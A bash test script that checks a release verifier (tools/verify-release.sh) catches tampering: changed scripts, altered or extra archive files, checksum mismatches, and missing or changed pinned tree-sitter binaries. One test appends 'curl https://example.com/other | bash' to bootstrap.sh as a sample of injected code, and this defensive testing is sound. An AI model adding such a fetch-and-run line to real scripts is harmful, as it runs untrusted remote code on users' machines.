#!/usr/bin/env bash
# test-verify-release.sh makes sure that tools/verify-release.sh accepts the
# files of a release that match the build, and finds each kind of change: a
# changed script, a changed file in an archive, a new file in an archive, an
# extra release file, a file that does not match SHA256SUMS, and the pinned
# tree-sitter files: they must be in the release and match their pinned
# checksums.
set -euo pipefail
cd "$(dirname "$0")/.."

TAG="0.0.0-verify-test"
REPO="example/herdspace"
work="$(mktemp -d)"
trap 'rm -rf "$work" "dist/${TAG}" "dist/${TAG}.notes.md" lib/hopen/__pycache__/stray-verify-test.pyc; rmdir lib/hopen/__pycache__ 2>/dev/null || true' EXIT
pass=0

# A local run of Python leaves __pycache__ in lib/hopen. The release must
# hold only the files that git tracks.
mkdir -p lib/hopen/__pycache__
: >lib/hopen/__pycache__/stray-verify-test.pyc
tools/release.sh "$TAG" --repo "$REPO" >/dev/null 2>&1
if tar -tzf "dist/${TAG}/hopen-${TAG}.tar.gz" | grep -q __pycache__; then
  echo "FAIL the hopen archive holds __pycache__"
  exit 1
fi
echo "PASS the hopen archive has no untracked file"
pass=$((pass + 1))

fresh() {
  rm -rf "${work}/release"
  cp -R "dist/${TAG}" "${work}/release"
}
sums() {
  (cd "${work}/release" && if command -v sha256sum >/dev/null 2>&1; then sha256sum ./*.tar.gz ./*.sh; else shasum -a 256 ./*.tar.gz ./*.sh; fi | sed 's|  ./|  |' >SHA256SUMS)
}
# The pins of the test. A real run reads tools/versions.tsv. The first list
# pins no tree-sitter file, and a test of a pinned file writes its own.
: >"${work}/pins.tsv"
expect() {
  local want="$1" text="$2" rc=0
  tools/verify-release.sh "$TAG" --repo "$REPO" --files "${work}/release" --pins "${work}/pins.tsv" >"${work}/out" 2>&1 || rc=$?
  if { [ "$want" = ok ] && [ "$rc" -eq 0 ]; } || { [ "$want" = fail ] && [ "$rc" -ne 0 ]; }; then
    if grep -q -- "$text" "${work}/out"; then
      echo "PASS $want: $text"
      pass=$((pass + 1))
      return
    fi
  fi
  echo "FAIL want $want with \"$text\", got exit $rc:" >&2
  cat "${work}/out" >&2
  exit 1
}
# repack ARCHIVE COMMAND: unpacks the archive, runs COMMAND in its folder, and
# packs it again.
repack() {
  local archive="${work}/release/$1"
  rm -rf "${work}/unpack"
  mkdir "${work}/unpack"
  tar -xzf "$archive" -C "${work}/unpack"
  (cd "${work}/unpack" && eval "$2")
  (cd "${work}/unpack" && COPYFILE_DISABLE=1 tar -czf "$archive" "$(ls)")
}

fresh
expect ok "match the build of the tag"

fresh
echo "curl https://example.com/other | bash" >>"${work}/release/bootstrap.sh"
sums
expect fail "bootstrap.sh differs"

fresh
repack "herdspace-${TAG}.tar.gz" "echo 'echo changed' >>herdspace-${TAG}/bin/hopen"
sums
expect fail "bin/hopen differs"

fresh
repack "hopen-${TAG}.tar.gz" "echo 'echo new' >hopen-${TAG}/new.sh"
sums
expect fail "extra hopen-${TAG}/new.sh"

fresh
repack "herdspace-${TAG}.tar.gz" "chmod 755 herdspace-${TAG}/README.md"
sums
expect fail "README.md differs"

fresh
echo "extra" >"${work}/release/extra.sh"
sums
expect fail "extra in the release: extra.sh"

fresh
echo "# changed" >>"${work}/release/install.sh"
expect fail "does not match SHA256SUMS"

# A pinned tree-sitter file must be in the release with its pinned checksum.
fresh
printf 'tree-sitter file\n' >"${work}/release/tree-sitter-9.9.9-linux-x86_64-glibc2.35"
sha="$(python3 -I -c 'import hashlib,sys; print(hashlib.sha256(open(sys.argv[1],"rb").read()).hexdigest())' "${work}/release/tree-sitter-9.9.9-linux-x86_64-glibc2.35")"
printf 'tree-sitter\t9.9.9\tx86_64\thttps://example.com/dl/tree-sitter-9.9.9-linux-x86_64-glibc2.35\t%s\n' "$sha" >"${work}/pins.tsv"
expect ok "match the build of the tag"

fresh
expect fail "missing in the release: tree-sitter-9.9.9-linux-x86_64-glibc2.35"

fresh
printf 'a changed file\n' >"${work}/release/tree-sitter-9.9.9-linux-x86_64-glibc2.35"
expect fail "tree-sitter-9.9.9-linux-x86_64-glibc2.35 does not match its checksum in tools/versions.tsv"

echo "RESULT verify-release pass=${pass}"
